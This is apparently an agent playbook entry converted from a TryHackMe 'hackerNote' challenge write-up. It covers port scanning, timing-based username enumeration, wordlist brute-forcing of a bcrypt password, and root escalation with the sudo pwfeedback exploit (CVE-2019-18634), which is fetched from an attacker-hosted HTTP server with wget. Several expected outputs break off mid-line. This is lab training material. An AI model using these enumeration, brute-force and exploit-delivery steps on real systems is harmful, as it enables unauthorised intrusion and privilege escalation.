---
id: challenge-hackernote-7152cb
name: hackerNote
description: A custom webapp, introducing username enumeration, custom wordlists and a basic privilege escalation exploit.
category: web
triggers: [hackernote, path_traversal, unknown]
tools: [nmap, burpsuite, curl, wget, python, file, hashcat, hydra, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-322dfa9a2488
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# hackerNote

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-322dfa9a2488.json` (`TECH-75EF57EEA68DAB45`)
**Source validation:** `imported`

## When to use

- hackerNote
- path_traversal
- Unknown

## Steps

### 1. Reconnaissance

Start Machine You're presented with a machine. Your first step should be recon. Scan the machine with nmap, work out what's running. Answer the questions below Which ports are open? (in numerical order) 22,80,8080* What programming language is the backend written in? Use nmap -sV to fingerprint the service version. Go*

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- 😵 https://admin.tryhac

### 2. Investigate

Now that you know what's running, you need to investigate. With webapps, the normal process is to click around. Create an account, use the web app as a user would and play close attention to details. Answer the questions below Create your own user account Completed Log in to your account Completed Try and log in to an invalid user account Completed Try and log in to your account, with an incorrect password. Completed Notice the timing difference. This allows user enumeration There's another way

**Expected:** view-source:http://{target_ip}/main.js console.log("Hello, World!"); async function postData(url = '', data = {}) { // Default options are marked with * const response = await fetch(url, { method: 'POST', // *GET, POST, PUT, DELETE, etc. cache: 'no-cache', // *default, no-cache, reload, force-cache, only-if-cached credentials: 'same-origin', // include, *same-origin, omit headers: { 'Content-Type': 'application/json' // 'Content-Type': 'application/x-www-form-urlencoded', }, redirect: 'follow', 

### 3. Exploit

Use the timing attack Now that we know there's a timing attack, we can write a python script to exploit it. The first step is working out how login requests work. You can use Burpsuite for this, but I prefer to use Firefox dev tools as I don't have to configure any proxies. Here we can see the login is a POST request to /api/user/login. This means we can make this request using CURL, python or another programming language of your choice. In python, we can use this code and the Requests library t

```python
def login(username, password):
    if username in users: ##If it's a valid username
        login_status = check_password(password) ##This takes a noticeable amount of time
        if login_status:
            return new_session_token()
        else:
            return "Username or password incorrect"
    else:
        return "Username or password incorrect"
```

**Expected:** ┌──(witty㉿kali)-[/usr/…/wordlists/seclists/Usernames/Names] └─$ head names.txt witty aaliyah aaren aarika aaron aartjan aarushi abagael abagail abahri using burp intruder GET /api/user/passwordhint/§witty§ HTTP/1.1 Host: {target_ip} User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0 Accept: */* Accept-Language: en-US,en;q=0.5 Accept-Encoding: gzip, deflate Connection: close Cache-Control: max-age=0 Response HTTP/1.1 200 OK Content-Type: application/json Date: Thu,

### 4. Attack Passwords

Download Task Files Next Step Now that we have a username, we need a password. Because the passwords are hashed with bcrypt and take a noticeable time to verify, bruteforcing with a large wordlist like rockyou is not feasible. Fortunately, this webapp has password hints! With the username that we found in the last step, we can retrieve the password hint. From this password hint, we can create a wordlist and (more) efficiently bruteforce the user's password. Create your wordlist The password hint

**Expected:** ┌──(witty㉿kali)-[~/Downloads] └─$ unzip wordlists.zip Archive: wordlists.zip extracting: colors.txt extracting: numbers.txt ┌──(witty㉿kali)-[~/Downloads] └─$ unzip hashcat-utils-1.9.zip Archive: hashcat-utils-1.9.zip 5f4f35d94b0229c41e61b2fd369c016b71ff9641 creating: hashcat-utils-1.9/ extracting: hashcat-utils-1.9/.gitignore inflating: hashcat-utils-1.9/CHANGES inflating: hashcat-utils-1.9/LICENSE inflating: hashcat-utils-1.9/README.md creating: hashcat-utils-1.9/bin/ extracting: hashcat-utils-

### 5. Escalate

Enumeration of privileges Now that you have an SSH session, you can grab the user flag. But that shouldn't be enough for you, you need root. A good first step for privilege escalation is seeing if you can run sudo. You have the password for the current user, so you can run the command: sudo -l This command tells you what commands you can run as the superuser with sudo. Unfortunately, the current user cannot run any commands as root. You may have noticed, however, that when you enter your passwor

**Expected:** james@hackernote:~$ sudo -l [sudo] password for james: ********** **** CVE ┌──(witty㉿kali)-[~/Downloads] └─$ cd sudo-cve-2019-18634 ┌──(witty㉿kali)-[~/Downloads/sudo-cve-2019-18634] └─$ ls exploit exploit.c LICENSE Makefile README.md ┌──(witty㉿kali)-[~/Downloads/sudo-cve-2019-18634] └─$ python3 -m http.server 1234 Serving HTTP on 0.0.0.0 port 1234 (http://0.0.0.0:1234/) ... {target_ip} - - [16/Mar/2023 14:41:29] "GET /exploit HTTP/1.1" 200 - james@hackernote:~$ cd /tmp james@hackernote:/tmp$ wge

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
